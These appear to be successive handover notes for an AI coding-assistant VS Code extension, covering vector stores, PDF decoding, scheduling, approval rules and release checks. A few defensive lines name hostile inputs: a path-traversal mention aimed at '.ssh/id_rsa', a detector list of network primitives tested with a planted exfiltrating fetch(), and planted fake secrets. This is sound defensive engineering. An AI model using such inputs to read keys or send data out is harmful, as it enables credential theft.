### Built since 0.22

- **Qdrant and Chroma** (`rag/qdrant`, `rag/chroma`), for *local* vector storage — a container
  on loopback, which is the case the user wanted. Hand-written REST, no vendor SDKs, because
  each client carries its own HTTP stack and invariant 2 requires core's `HttpClient`.
  Three adapter-shaping differences: Qdrant rejects string point ids (hashed to deterministic
  UUIDs, real id in the payload), Qdrant has nowhere to record ownership (a marker *point*
  where OpenSearch uses `_meta`), Chroma keys operations by collection UUID and returns
  distances rather than scores.
- **Copying an index between stores** (`rag/syncStores.ts`), so switching backend does not mean
  re-embedding. The guard is the feature: vectors are only comparable within one model, width
  and chunking, so it refuses unless the *source's manifest* matches what is configured now.
  Mixing embeddings yields confident, plausible, wrong neighbours with **no error anywhere**.
- **PDF** (`documents/pdf.ts`). Following `ToUnicode` is not optional — every modern producer
  subset-embeds `Identity-H` fonts, and an Edge-printed page was *entirely* undecodable until
  CMaps were followed. The quality gate is load-bearing: glyph soup is withheld, never returned.
- **Expert budget, estimate and assessment.** Budget is per chat, set from the header, adjustable
  mid-turn; the expert is told what remains so it plans to fit; it estimates the whole task with
  its plan; and it can assess the junior from *probe answers* rather than from the model's name.
- **Junior mode plans in checkpoints** and reviews each one — framed as a cost measure, because
  read as a quality ritual it produces a review after every edit.
- **Syntax highlighting** in chat and in approval diffs, no library. A new file renders as a file
  rather than an all-green diff against nothing.

### Bugs worth not reintroducing

- **A background run must not drop replies the user asked for.** 0.22's suppression was an
  *allow* list of two message types, which also swallowed `expert`, `settings` and friends —
  so with a one-minute schedule, opening Settings during a run left the tab on "Checking…".
  Now a deny list of conversation traffic (`host/backgroundMessages.ts`); the default is send.
  The failure modes are not symmetric: a stray transcript line is cosmetic, a dropped reply is
  a control that never answers.
- **Index manifests are keyed on `index@storeId`.** Keyed on the name alone, switching backend
  left a manifest asserting the new empty collection was already populated — the indexer skipped
  everything and search returned nothing, silently.
- **`path.resolve` keeps a trailing separator on a path that is already a root**, so
  `root + path.sep` matched nothing for a UNC share or a drive root. `isWithinRoot` is exported
  precisely so the test calls the shipped code rather than a copy of it.
- **Models over-escape Windows paths** — eight backslashes arrived for a NAS path, four survived
  parsing, and `path.resolve` turned that into a `C:\` path. Repaired (`fs/windowsPath.ts`)
  rather than refused, because the collapsed forms are not valid paths in the first place.
- **The scheduler died with the webview.** The bridge is created once per window now and the view
  attaches to it; the extension activates on `onStartupFinished` with a config-only poller that
  builds the bridge when something is due, so §11's "nothing spawns at startup" still holds.
  There is also a watchdog, because the timer stopped twice leaving no trace.
- **The Python tab never received its own saved settings** — only the resolved status, used for
  placeholders. Fields rendered blank, which reads as data loss and would have cleared them on
  the next save.

### Two rules added to the approval model

- **`ALWAYS_ASK_TOOLS`** (`approval/policy.ts`): creating, updating or deleting a Python tool,
  and writing or deleting a skill, are never auto-approved — not by a category toggle and not by
  the always-allow list, which is checked *after*. These write code that later runs or prose
  later injected into context, and auto-approving their creation compounds.
- **Reading outside the workspace is approvable in the chat**, showing the resolved path. The
  deny list is consulted *before* asking, writes never ask, and a scheduled run has no
  `requestPathAccess` at all — nobody is there, so an unattended run cannot widen its own access.

### Still not done

`MANUAL_VERIFICATION.md` remains largely unrun and is still the oldest debt — but **A6 is now
`pnpm audit:secrets`** and passes against real storage (38 files, nothing secret-shaped), which
is the first time that check has been run since Phase 6b. It was worth automating precisely
because it needed no judgement: a grep done by hand is done once and never again. Verified
non-vacuous by planting a Bearer token, an `sk-` key and a basic-auth URL. The rest of Session A
is about what the UI shows and no script can see that. OCR for scanned PDFs needs a
dependency. **Phase 9b is decided (2026-08-19).** Editing and file creation in a scheduled run are granted
by ticking the tools when the schedule is written — that allowlist *is* the approval, made in
advance for one named job, and the default remains nothing. What a schedule can never be granted
is `NEVER_AVAILABLE_TO_SCHEDULES`: creating or updating a Python tool, and writing or deleting a
skill. Authorising a *change* and authorising a *capability* are different acts, and §13 requires
approval showing the source — which cannot happen unattended. Note this had to be repeated in
`schedule/runner.ts` because a scheduled run **replaces** the approval gate rather than wrapping
it, so `ALWAYS_ASK_TOOLS` in `approval/policy.ts` never runs for it.

Publishing automation is **not wanted** — the user decided against it on 2026-08-19; manual
upload stays. `apps/host` multi-user is
unchanged and still unsafe. Publishing is still manual — no `VSCE_PAT`.

**Almost nothing built in the last three sessions has been rendered in a real Extension Host.**
jsdom covers behaviour; there are now render tests for `Select`, `DismissableProblems`,
`ExpertBudget`, `ExpertSpend`, `ExpertTab`, `PythonTab`, `SearchActivity` and `DiffView`. Write
one for any component with behaviour — several bugs this session would have been caught by one.

---

## Previous handover — 2026-08-15, superseded above

**Marketplace is on 0.22.1** (queried 2026-08-15, gallery API — not inferred). `main` is clean.
861 tests, 1 skipped. Artifact `apps/vscode/light-code-vscode-0.22.1.vsix`.

### The one lesson worth carrying forward

**Twice this session a fix was correct and irrelevant, because it was at the wrong layer.** The
scheduler was "fixed" by repairing `isDue` — a real bug — and still never fired, because the
timer it feeds was being destroyed with the webview. Confinement was correct in every unit test
and still refused every network share, because the tests re-derived the comparison instead of
calling it.

The habit that resolved both: **get evidence from the running system before changing anything.**
Reading the user's actual `config.json` showed the schedule firing twice and then stopping,
which ruled out the logic and pointed at lifetime. Probing `path.resolve` on a UNC root showed
the doubled separator in one line. Neither would have come from reading the code again.

### Built today

- **The bridge outlives the webview.** It was created per `resolveWebviewView`, so the
  conversation, MCP connections and schedule timer all died when the panel was torn down — and
  the extension did not even activate until the panel was opened. Now `activate()` owns one
  bridge for the window; `WebviewTransport` retargets rather than being rebuilt, and
  `ChatBridge.resync()` pushes the transcript back to a newly created view. Activation is
  `onStartupFinished`, with a poller that reads *only* config and constructs the bridge when a
  schedule is genuinely due — §11's "nothing spawns at VS Code startup" still holds, and the
  VSIX smoke test proves `activate()` completes without building one.
- **That poller is also a watchdog.** It reads `ChatBridge.schedulerHealth()` and restarts the
  timer when the last tick goes stale. The timer has now stopped twice with nothing in the log;
  watching it is the honest response to that, and there is a manual **Restart** button plus a
  visible "last checked" time in the Schedules tab. A wedged run cannot hold the scheduler
  forever either.
- **Scheduled runs are backgrounded.** They used to call `startNewTask()` on the one shared
  conversation, so a job firing mid-chat wiped the user's transcript. The run snapshots
  conversation, task id, spilled handles, read-file set and checkpoint and restores them in the
  `finally` — **restored before anything else awaits**, so a message arriving as the run ends
  finds the right conversation. UI messages are suppressed by an allowlist
  (`BACKGROUND_SAFE_MESSAGES`), so a type added later is silent by default rather than leaking.
  Chat and schedules are serialized: a schedule defers while `userTurnRunning`, and a user
  message waits on `scheduledRunInFlight`.
- **Reading outside the workspace is approvable in the chat** (`requestPathAccess` on
  `ToolExecutionContext`). The prompt shows the *resolved* path. The deny list is consulted
  **before** asking, so a key can never be approved; writes never ask, because checkpoints
  snapshot only the workspace; and a scheduled run has no `requestPathAccess` at all, so an
  unattended run cannot widen its own filesystem access. "Always" stores the containing folder.
- **PDF, with no dependency** (`documents/pdf.ts`). See below.
- `notify` takes Markdown `details`, opened as a document from the toast. A VS Code
  notification is a plain string plus buttons — no Markdown, no table, no colour, and newlines
  are collapsed — so a multi-line `message` is flattened deliberately rather than left to be
  mangled.
- Clearing: individual run logs (keyed on start time, not index — the list is re-sorted and
  capped), whole-schedule and all-schedule run logs, the documentation index, and the red
  "Not loaded" problem lists.

### The containment bug, because it will look like a rounding error

`path.resolve` leaves a trailing separator on any path that is **already a root** — a UNC share
root keeps it, and so does a drive root. So `root + path.sep` built a doubled separator and
matched nothing. Adding a share under "Folders it may read" was silently useless, which is the
one case that setting exists for, and the model kept suggesting the file be copied into the
workspace because that is what the error told it.

The comparison is now `isWithinRoot`, **exported so the test calls the shipped code**. A test
that re-derives the comparison agrees with itself and passes either way. Verified non-vacuous:
reverting the fix fails exactly the UNC and drive-root cases.

Also: Windows reports `UNKNOWN`, not `ENOENT`, for a UNC host it cannot reach, and
`realpathAllowingMissing` rethrew it — a mistyped server name escaped as an unhandled error from
inside a tool. Unresolvable codes now fall through to confinement.

### PDF — what it does and what it refuses

Zero dependency, because pdf.js is megabytes every user downloads whether or not they open a
PDF. Objects are indexed by scanning (not via the xref, which is the part a damaged or
incrementally updated file gets wrong), each page's resources resolve `/F4` to a font, and the
font's `ToUnicode` CMap decodes its codes.

**Following `ToUnicode` is not optional.** Every modern producer subset-embeds fonts with
`Identity-H`, where codes are two-byte glyph indices meaningful only inside that file. Measured:
a page printed by Edge came back *entirely* undecodable until CMaps were followed.

Three things the first version got wrong, all found against a real file and none of which a
hand-written fixture would have contained:
- Chromium emits **one `Td` per glyph**, so treating `Td` as a line break put one character on
  each line. Only a *vertical* move, a `Tm` with a changed y, `T*` or `ET` is a break.
- `<<` opens a dictionary, not a hex string. Skipping one character landed on the second `<` and
  read `<</MCID 0 >>` as hex, contributing a stray character mid-text.
- A `(` inside a string is escaped but a `)` in a nested balanced pair is not, so the content
  stream is scanned rather than regexed.

**The quality gate is the load-bearing part.** Text that decodes to glyph soup is *withheld*,
not returned — a model handed mojibake summarises it confidently and is wrong, which is worse
than being told to convert the file. The same gate catches a scanned PDF. Encrypted files are
detected separately, because "no text" would send the user after the wrong problem.

`documents/fixtures/chromium-report.pdf` is a genuine Edge-printed PDF, checked in on purpose:
regenerate one with `msedge --headless=new --print-to-pdf=out.pdf page.html` if another producer
needs covering.

### Still not done

`MANUAL_VERIFICATION.md` has never been run and is now by a distance the oldest debt — Session A
is the security properties, and this session added two more of them (in-chat path approval, and
the deny list beating it). Consultation cap. Qdrant and Chroma (the seam is ready; OpenSearch
works and `search_docs` degrades lexically, so this is optional rather than blocking). Phase 9b
is done bar an explicit decision on widening what a schedule may do.

**Never rendered in a real Extension Host:** the theme, Junior mode, the cost meter, the
dispatcher section, the search panel, and everything added today. jsdom tests prove behaviour,
not appearance — `packages/ui/src/settings/DismissableProblems.test.tsx` and `Select.test.tsx`
are the pattern to copy for any component with behaviour.

---

## Previous handover — 2026-08-14 (fourth), superseded above

**Confirmed working in a real install:** Python tools and the Skills tab. Those were the
two oldest untested paths in the project and they are now closed. The rest of the UI still has
not been rendered — see below.

**Where the code is.** `main`, clean, 685 tests. Artifact `light-code-vscode-0.15.0.vsix` (0.16.0
pending the changeset in `.changeset/`). Marketplace was on 0.11.0 at last check; 0.12.0 and
0.13.0 were versioned and never published. **Query the gallery, never trust a version here.**

### Built today, in order

- **Junior mode** (§12b) with a persistent expert session. Measured, not assumed: cold
  consultation $0.187 / 18,643 cache-creation tokens, resumed $0.0099 reading the same cache.
  **Do not re-tighten the guidance to "consult as little as possible"** — that was only correct
  while every call was a cold start, and the session inverted it.
- **The dispatcher is wired now.** `retrieval.dispatcher` in Settings → Search, off by default.
  MCP and Python tools become `dispatchOnly`; built-ins stay listed. A test found the real
  tradeoff: it halves the prompt at forty tools and **makes it bigger at three**, because
  `call_tool` carries its own description. The tab shows the hidden-tool count for that reason.
- **`forget_docs`** releases used documentation, derived from the transcript like superseding.
- **Skills across several folders**: one writable (`skills.dir`), read-only extras
  (`skills.paths`), `PATH`-style precedence, shadowing reported. `skills` is user-scope only.
- **Automatic documentation reindexing**, fingerprinted and debounced 3s.
- **`embedder.indexPrefix`**, applying to both derived index names.
- **Search activity panel** — every query the model ran, whether it was semantic or lexical,
  and a box to run one by hand through the same path.

### Things worth not rediscovering

- **`search_docs` never serves a schema from the index.** A hit resolves to a *name*; the
  parameters come from the live registry, and a hit for a tool that no longer exists is
  dropped. That is why a stale index costs findability and never correctness.
- **The lexical fallback is load-bearing**, not polish. Without it, enabling the dispatcher
  with no vector store would make every MCP tool permanently unreachable.
- **Nothing breaks when OpenSearch is down.** Every path is guarded: `resolveSearch` returns
  undefined and the tools are simply not offered; `search_codebase` and `search_opensearch`
  return tool errors; `search_docs` falls back to lexical; index listing catches to `[]`; the
  auto-reindex logs and retries. Chat, editing, commands, MCP and the expert never touch it.
- ~~**Python tool folders stay singular, deliberately**~~ (decided 2026-08-14, **reversed 0.99.0**).
  The reasoning was that read-only extras would need a second approval-hash store outside
  `.registry.json`. They do not — each folder carries its own, so the pin works per folder and
  nothing is stored twice. See "Python tools live in more than one folder now".

### Components can be render-tested now — use it

**There is a DOM environment as of 2026-08-14.** One dev dependency (`jsdom`), opted into per
file with `// @vitest-environment jsdom`, so the six hundred node tests do not pay for it. The
vitest glob also now matches `*.test.tsx`, which it did not before — a component test could not
have run even if someone had written one, which is a large part of why none existed.

`packages/ui/src/Select.test.tsx` is the first, rendered with `react-dom/client` and React's own
`act` rather than a testing library — one dependency buys the capability, and what is worth
pinning here is events on real DOM nodes. **Write one for any component with behaviour.** The
scroll-close bug that reached real use is now covered, and verified non-vacuous by reverting
the fix and watching it fail.

jsdom has no layout, so `scrollIntoView` does not exist on its elements. Stub it in the test
rather than guarding the call in shipping code — every real browser has it.

**Still unrendered in a real Extension Host:** the theme, Junior mode, the cost meter, the
dispatcher section and the search panel. A jsdom test proves behaviour, not appearance.

### Not built

Consultation cap; Qdrant (seam ready, now optional since OpenSearch works and `search_docs`
degrades lexically); Chroma; Phase 9b (gated on an explicit decision);
`MANUAL_VERIFICATION.md`, still never run and still the oldest debt.

---

## Previous handover — 2026-08-14 (third session), superseded above

**Where the code is.** `main` at `a11e850`, clean. **652 tests**, 1 skipped. Lint, build,
typecheck, invariant-4 and the VSIX smoke test all green. Packaged artifact is
`apps/vscode/light-code-vscode-0.13.0.vsix`, and its contents were verified by extracting it
and grepping both bundles — not by trusting timestamps, which misled once this session.

**Marketplace was on 0.11.0** (queried 2026-08-14). 0.12.0 was versioned and never published;
0.13.0 supersedes it. **Query the gallery, never repeat a version from this file** — that note
has been stale three times now.

### The single most important fact for the next session

**Nothing built today has ever been rendered.** Six user-facing features shipped into the VSIX
— theme and motion, the custom `Select`, the expert colour, Junior mode, the cost meter, the
Appearance tab — and the webview has never painted once. The smoke test stubs `vscode` and
calls `activate()`; it does not mount React. There is no DOM test environment in this repo
(`environment: 'node'`, glob `*.test.ts`), so **no component here has ever been render-tested**,
which predates today but is why the dropdown fix had to be made twice.

Before building anything else on top, install the VSIX and open the panel. Most likely to be
wrong, in order: the `Select` popup position (it is `position: fixed` with a flip-upward rule,
opened from the bottom of a narrow sidebar); the Python and Skills tabs (still never opened);
green against a light editor theme.

### Junior mode (0.13.0) — and the measurement that shaped it

A cheap model works, the Claude CLI expert plans. `JUNIOR_MODE` in `modes/builtin.ts`; the
guidance text *is* the feature.

**Measured against CLI 2.1.227, not assumed** — a cold consultation pays
`cache_creation_input_tokens: 18643` to establish Claude Code's own prompt and tools, costing
**$0.187 to reply "OK"**. Resuming the session reads that same cache and costs **$0.0099**.
Nineteen times cheaper. `consultExpert` captures `session_id` and passes `--resume`; the
session is task-scoped and reset with the task; a stale id degrades to a cold start rather
than failing the turn. Cache TTL is 1 hour (`ephemeral_1h_input_tokens`), so this holds while
a session is active.

**This inverted the design.** The first cost analysis said "ration consultations severely",
which was true only because every one was a cold start. With a session the first is expensive
and the rest are cheap, so the guidance now says *make the first one count and never repeat
context afterwards*. Do not re-tighten it back to "consult as little as possible" without
re-measuring.

**The expert cannot reach any Light Code tool.** It is a separate CLI process holding only
`Read`/`Grep`/`Glob` — no MCP tool, no Python tool, no `search_docs`, and no way to discover
they exist. `expert/briefing.ts` sends an inventory once per session: **names and one-line
descriptions, never JSON schemas** (forty tools is a few hundred tokens as a list and
thousands as schemas), sent only on a cold session because a resumed expert still has it.

**Cost is metered in the chat**, above the token bar, scoped to the task. Failed consultations
are counted — one that errored partway can still have cost money — and unpriced ones are
tracked separately rather than added as zero, so the total never looks exact while being
incomplete. **Estimates of what the mode saves are unmeasured**: roughly 40–70% on a typical
task, order-of-magnitude only. The meter exists so this stops being a guess.

### Still inert: the dispatcher

`call_tool`, `search_docs`, `dispatchOnly` registration and `buildDocCorpus` all exist and are
tested (30 tests), and **nothing in `host/bridge.ts` registers them**. Consequence worth
knowing: the expert briefing asks `combined.get('search_docs')`, gets `undefined`, and tells
the expert to ask the junior directly instead of naming `search_docs`. It degrades correctly,
but the full loop (expert → "look it up" → junior fetches → reports back) needs the wiring.

Remaining work, in order:
1. Config: a `retrieval` block (user-scope only — it names an index and an embedder), off by default.
2. Bridge: register MCP and Python tools `dispatchOnly`; register `call_tool` and `search_docs`;
   build the docs index from `buildDocCorpus`.
3. Eviction — the user asked to drop retrieved docs back out of context. `context/supersede.ts`
   already does this for superseded `read_file` results and is where to extend.
4. A **Search tab panel** (user-requested): recent queries and an ad-hoc box. `runDocsSearch` is
   already split out from the tool so the panel runs the identical path.

**Do not** index a tool already advertised in the prompt, and do not let `search_docs` serve a
schema from the index — both load-bearing, explained in `rag/toolDocs.ts`.

### UI conventions introduced today — read before touching `packages/ui`

- **`styles.ts` is a constructable stylesheet (`adoptedStyleSheets`), deliberately.** It is
  CSSOM, so it is not subject to `style-src`, and the webview keeps `default-src 'none'` with
  no `style-src` entry. **Do not convert it to a `<style>` tag or a bundled `.css` import** —
  either reintroduces the allowance it exists to avoid.
- **Hover is an inset `box-shadow`, not `background-color`.** Inline styles beat stylesheet
  rules and nearly every button sets its own background inline, so a `background-color` rule
  is silently ignored on exactly the buttons that matter.
- **There are no native `<select>` elements left.** A dropdown popup paints its selected row
  with the system highlight, which no CSS reaches, and macOS ignores CSS in that popup
  entirely. `Select.tsx` renders its own listbox. Do not reintroduce `<select>`.
- Two colour families, `accent` and `expert`, both written by the shared `writeTokens` so
  their token shapes cannot drift. Text colour on either is *computed* (`contrastFor`),
  because the default accent is green and white-on-green fails.
- The expert colour marks **authorship**: an `ask_expert` result is Claude's words and is
  coloured as such; a merely `expertInformed` reply is the primary model's own text and gets a
  small chip instead. Do not collapse the two.

---

## Previous handover — 2026-08-14 (second session), superseded above

**Three things changed today. The first two close long-standing unknowns.**

1. **OpenSearch indexing is verified against the user's real cluster.** They confirmed it
   works. This was blocker #1 in the previous handover and it is gone — indexing is no longer
   an unproven path, and the Qdrant work is unblocked.
2. **The marketplace is on 0.11.0**, published 2026-08-13. Queried directly, not inferred.
   The note below claiming 0.8.1 was stale *again* — that is now three times. **Query the
   gallery. Do not repeat a version from this file.**
3. **Two features landed** (see §12's dispatcher subsection and §19): the `VectorStore` seam,
   and a `call_tool` + `search_docs` dispatcher so tool schemas can leave the prompt.

**Where the code is.** `main` at `cd10643`, clean, everything committed. 615 tests passing,
1 skipped (the symlink case). Build and lint green. Latest built artifact is still
`light-code-vscode-0.11.0.vsix`; the Skills tab, the seam and the dispatcher all landed after
it, so the next package is 0.12.0.

**The dispatcher is built but NOT yet wired into the bridge.** This is the important caveat:
`call_tool`, `search_docs`, `dispatchOnly` registration and the doc corpus all exist and are
tested, but nothing in `host/bridge.ts` registers MCP or Python tools as `dispatchOnly`, and
no config key turns it on. It is inert in the running product. Remaining work, in order:

1. Config: a `retrieval` block (user-scope only — it names an index and an embedder) with the
   dispatcher off by default.
2. Bridge: register MCP and Python tools `dispatchOnly` when it is on; register `call_tool`
   and `search_docs`; build the docs index from `buildDocCorpus`.
3. Eviction — the user explicitly asked to be able to drop retrieved docs back out of
   context. `context/supersede.ts` already does exactly this for superseded `read_file`
   results and is the place to extend.
4. A **Search tab panel** (user-requested): recent queries and an ad-hoc query box.
   `runDocsSearch` is already split out from the tool so the panel can run the identical path.

**Do not** index a tool that is already advertised in the prompt, and do not let `search_docs`
serve a schema from the index — both are load-bearing and explained in `rag/toolDocs.ts`.

---

## Previous handover — written 2026-08-14, superseded above

**Where things are.** `main` is clean at `d90f15a`; everything is committed and pushed except
this handover. Latest built artifact is `light-code-vscode-0.11.0.vsix`; the Skills tab landed
after it, so the next package will be 0.12.0. The marketplace listing was on **0.8.1** at last
check and 0.10.0 was uploaded on 2026-08-13 but had not appeared — **query the gallery, do not
trust this paragraph** (trap: two claims in these notes were stale for months).

**Blocked on the user — do not start these without their input:**
1. ~~Verify OpenSearch indexing against their real cluster.~~ **Done 2026-08-14 — it works.**
2. **Open the Python tab and the Skills tab in a real Extension Host.** Phase 9 and the Skills
   tab were driven entirely from scripts. Most likely place for a bug. Still outstanding.

**Agreed next build, in this order — decided 2026-08-13, do not re-litigate:**
1. *After* OpenSearch is verified: extract a `VectorStore` interface, then add **Qdrant**.
   Note the seam does **not** exist — `rag/opensearch/*` is concrete and
   `vectorStoreSchema.kind` is `z.literal('opensearch')`, so this starts with the refactor.
2. Then Chroma, if still wanted.
3. Then decide whether skills should move into a vector store (`search_docs`). **Not** by
   varying tool definitions per turn — §12 forbids that specifically.

**Known and unfixed:** the user reported a turn that ended silently ("nothing happened, I had
to send another message"). The obvious cause is ruled out — a turn with no text and no tool
call already emits an explicit error. Undiagnosed for want of a transcript. If it recurs, the
`Light Code` output channel has the turn log.

**Do not build** Phase 9b (scheduled prompts) without an explicit decision; see below.

**A rule earned twice this week:** before repeating any claim about the running system —
especially from this file — check it. Grep for the config key, query the registry, run the
command. The step cap was documented as configurable since Phase 0 and nothing passed it; the
published-version note was wrong for eight releases and was repeated to the user as fact.

---

**Still outstanding, and now the oldest debt in the project:** `MANUAL_VERIFICATION.md` has
never been run. Session A is the security properties — deny actually blocking execution, the
approval prompt showing ground truth, and the exact-match command allowlist. 0.4.0 adds two
things that raise the stakes: a tool that spends money, and a checkbox that can disable TLS
verification. Neither is covered by an automated test.

**Phase 8 done — release engineering. It found a bug that would have shipped a dead
extension:**
- **`@vscode/ripgrep` was imported from core**, which put a *top-level* `require` for it
  into the bundle. That package is not inside the VSIX under `--no-dependencies`, so
  **every published install would have failed to activate with `MODULE_NOT_FOUND`** — not a
  broken search tool, a dead extension. `pnpm build`, `pnpm typecheck`, `pnpm test` and
  `vsce package` all passed. Nothing in the pipeline had ever looked at the artifact.
- Fixed properly rather than patched: **core no longer knows ripgrep exists.** The binary
  path arrives via `ToolExecutionContext.ripgrepPath`, supplied by the host — which is what
  §4 required all along, since a platform-specific binary is a platform concern. The host
  resolves `dist/bin/rg` (packaged) or falls back to `@vscode/ripgrep` (F5 from source),
  and the fallback is a **lazy call expression inside a function**, never an import: an
  import is hoisted back to a top-level require and reintroduces the bug. There is a
  comment saying so at the call site. Missing ripgrep now degrades two tools with a clear
  message instead of taking activation down.
- `scripts/smoke-test-vsix.mjs` — **extracts the packaged VSIX, loads `extension.js` with a
  stubbed `vscode`, and calls `activate()`.** This is the check whose absence let the above
  through, and it runs in CI on every push. It also asserts that every asset the manifest
  references is actually in the package.
- `scripts/check-no-external-urls.mjs` — **invariant 4's CI check, which CLAUDE.md had
  claimed since Phase 0 and which did not exist.** Not "no URL strings": presets and
  placeholders legitimately appear in the bundle. It is (a) an allowlist of hosts, each
  with a recorded reason, so a *new* host is a deliberate decision rather than an unnoticed
  diff, and (b) **no network primitives at all in `webview.js`** — `fetch`, `XMLHttpRequest`,
  `WebSocket`, `EventSource`, `sendBeacon`. Verified non-vacuous by planting an exfiltrating
  `fetch()` and confirming both detectors fire.
- **Platform-specific VSIXes.** ripgrep ships one npm package per platform, so the release
  workflow builds six targets and each carries exactly one ~5MB binary.
  `scripts/fetch-ripgrep.mjs` fetches a cross-platform binary via `npm pack` (a build step,
  not something the product does). `esbuild.mjs --target=` selects it and **clears
  `dist/bin` first** — otherwise a linux build followed by a win32 build ships both.
- `.github/workflows/release.yml` — manual dispatch only, with an explicit publish choice.
  Refuses to run if the manifest version does not match the requested one. Open VSX is
  `continue-on-error` so a failure there cannot leave the main marketplace half-published.
- CI now also runs an **offline job**: full suite plus VSIX activation with outbound 80/443
  rejected, proving nothing in startup silently depends on being online.
- README rewritten — **it is the marketplace listing page**, and it previously said
  "early scaffold. Not yet usable." Now carries the honest capabilities-and-limits section
  §3 requires, including no sandboxing and no protection from same-user processes.
- Changesets configured with `@light-code/core` and `@light-code/ui` on the ignore list;
  they are bundled, never published, and would otherwise be pushed to npm every release.

**Still to do before publishing:** create the Azure DevOps PAT and the Open VSX token (only
the user can), add them as `VSCE_PAT` / `OVSX_PAT` repository secrets, and run the Release
workflow. `pnpm verify:release` runs the whole gate locally.

**Phase 7 done — Anthropic and Gemini, images, `@` mentions, context management:**
- `providers/schema.ts` — tool schema translation per wire format, the surface §11 names as
  a silent-failure source. The rule is **translate structure, drop what a target cannot
  represent, never pass through and hope**: a provider that does not understand a keyword
  usually *ignores* it, so the model emits arguments the tool rejects and nothing points at
  the schema. Gemini is the strict one — `additionalProperties`, `oneOf`, `minLength` and
  friends are a 400, not a warning — so they are pruned **recursively**. Pruning only the
  top level looks correct against a flat schema and breaks on any nested array or object;
  there is a test for exactly that, and another proving a property literally *named*
  `format` or `default` is not mistaken for a keyword.
- `providers/anthropic.ts` — three divergences, each silent if missed: the system prompt is
  a top-level `system` parameter, tool results are `user` messages carrying `tool_result`
  blocks (and **consecutive results must be merged**, or parallel tool calls produce an
  invalid alternation), and content is a block array. Streaming accumulates
  `input_json_delta` fragments per block index until `content_block_stop`.
- `providers/gemini.ts` — diverges further. Model id in the URL path; **`alt=sse` is
  required** or the response is a chunked JSON array that parses fine until a large response
  splits mid-object; the assistant role is `model`; and **function calls carry no id**,
  while the loop, transcript and approval gate all key results by id — so one is synthesised
  and mapped back by *name*, which is all Gemini offers to match on.
- **`ApiKeyAuthStrategy` is now wire-format-aware.** Anthropic wants `x-api-key`, Gemini
  wants `x-goog-api-key`, OpenAI wants `Authorization: Bearer`. Hardcoding Bearer would have
  produced a 401 that reads as a bad key rather than a bad header. Derived from the profile,
  still overridable for a gateway that fronts a provider differently.
- `context/supersede.ts` — drops superseded `read_file` results. Two constraints: only
  reads (a repeated `execute_command` is not redundant — running the tests twice gives two
  real answers), and the tool message is **replaced, not removed**, because deleting it
  orphans the tool call and every provider rejects that. Keyed on full arguments, so reading
  lines 1–100 and then 200–300 does not supersede.
- `context/compact.ts` — `findSafeBoundary` walks **backwards** from the preferred cut until
  no tool call is separated from its result; forwards would silently discard turns the user
  just had. Returns 0 for "do not compact" rather than cutting anyway. Failure leaves history
  untouched, and a summary larger than what it replaced is refused.
- `context/budget.ts` — estimates, and the UI says so. A real tokeniser means a WASM blob
  per encoding and would still be wrong for a gateway that rewrites the prompt; the point is
  proportion, and a 10% error does not change "tool results are 70% of the window".
- `context/mentions.ts` — **`@` mentions, requested mid-phase.** Not a tool: the user named
  the path, so there is nothing to decide and nothing to approve. But a mention path is
  user-typed text, not a capability, so it goes through `confine()` and the deny list
  exactly as a tool path does — `@../../../.ssh/id_rsa` fails the same way.
- **`Conversation` now holds two views.** `toArray()` is the full record (persisted and
  rendered); `toModelMessages()` applies compaction. Compacting in place would save the same
  tokens but turn the stored transcript into a summary of the session rather than the
  session — which Phase 6b explicitly forbids.
- UI: `TokenBar` (proportional bar, expandable breakdown, cache hit rate), composer image
  attachment via button/paste/drop gated on the capability table, and `@` autocomplete
  backed by `vscode.workspace.findFiles` so `files.exclude` is honoured for free.
- 373 unit tests (up from 272).

**Prefix stability is now asserted in CI, not just watched.** The plan's Verify step was
"run a 40-turn session and watch the token bar; if cache hit rate collapses, something is
mutating the prefix". That is a good live check but slow and indirect, so
`agent/prefixStability.test.ts` asserts the property directly across **all three adapters**:
three turns with a growing conversation must produce a byte-identical tool block, and
Anthropic's `system` / Gemini's `systemInstruction` must not drift. Key *ordering* is
covered too — two deeply-equal objects that serialise differently defeat a prefix cache just
as thoroughly as different content.

**Not yet verified against live Anthropic or Gemini endpoints.** Both adapters are covered
by mock-stream tests built from the documented event shapes, and DeepSeek still works
through the OpenAI adapter, but neither new wire format has been exercised against the real
service. Watch specifically for: Anthropic's alternation rules on a long tool-heavy session,
and whether Gemini's function-call-name matching survives two calls to the same tool in one
turn.

**Plan changed 2026-08-09 — Phase 8b, vector stores and semantic retrieval.** User-requested:
OpenSearch, Qdrant, or Chroma, selectable per data type, defaulting to Qdrant for codebase
indexing and OpenSearch for skills and tool documentation. This **reverses three recorded
decisions** (§6, §12, §18), which is why the reasoning is written into each of those sections
rather than only into the plan. Three things to carry into that phase:
- **Retrieval is exposed as tools, never as dynamic tool definitions.** §12's objection was
  specifically that varying the front of the prompt per turn destroys the cache prefix, and
  that cost has not changed. `search_docs`/`search_codebase` return tool results instead.
- **`vectorStores`, `embedder`, `collections` are user-scope only** (invariant 5). A
  workspace that could set the embedder URL would exfiltrate your source code on open.
- Sequenced **after Phase 8 (release)** — nothing in v1 needs it.

**Phase 6b done — task history and session persistence:**
- `history/types.ts` — `Task` stores **only** the model-facing `ChatMessage[]`. What the UI
  renders is derived from it by `history/transcript.ts`, never stored alongside it: two
  saved views of one conversation would drift, which is the same reasoning as §15's
  single-schema rule. `TranscriptEntry` is now the shared shape, and `DisplayMessage` in
  the UI is defined as that type plus a `pending` flag, so a restored task renders through
  exactly the same path as a streaming one.
- `CONTROL_TOOLS` and `formatToolArguments` **moved from `bridge.ts` into core**, because
  the live transcript and a restored one have to agree about how a task looked.
- `history/titles.ts` — title from the first user message. Deliberately not model-generated:
  that costs a request per task, and what the user typed describes the intent better than a
  summary of what happened.
- `apps/vscode/src/platform/taskStore.ts` — one JSON file per task plus an `index.json`.
  **The index is a cache; the task files are the truth.** A missing or unparseable index is
  rebuilt by scanning rather than reported as "no history" — otherwise one corrupt write
  silently erases the whole list while the transcripts sit intact on disk. Writes go to a
  temp file and rename, so an interrupted write cannot replace a good transcript with a
  truncated one.
- Tasks live in **global** storage, not the workspace: a transcript is the user's, not the
  repository's, and `.lightcode/` is checked in. They are *listed* per workspace.
- `RecordingTruncationStore` wraps the spill store so a task knows which spilled results it
  owns; deleting a task deletes them. A wrapper rather than threading the handle back out
  through every tool's `ToolResult`.
- The active task id lives in `workspaceState`, so a reload reopens **the conversation that
  was in progress** rather than the most recent one — those differ as soon as the user
  reopens an older task.
- Saving happens in the turn's `finally`, so a cancelled or errored turn is still persisted.
  A turn that failed halfway is exactly the one worth seeing again.
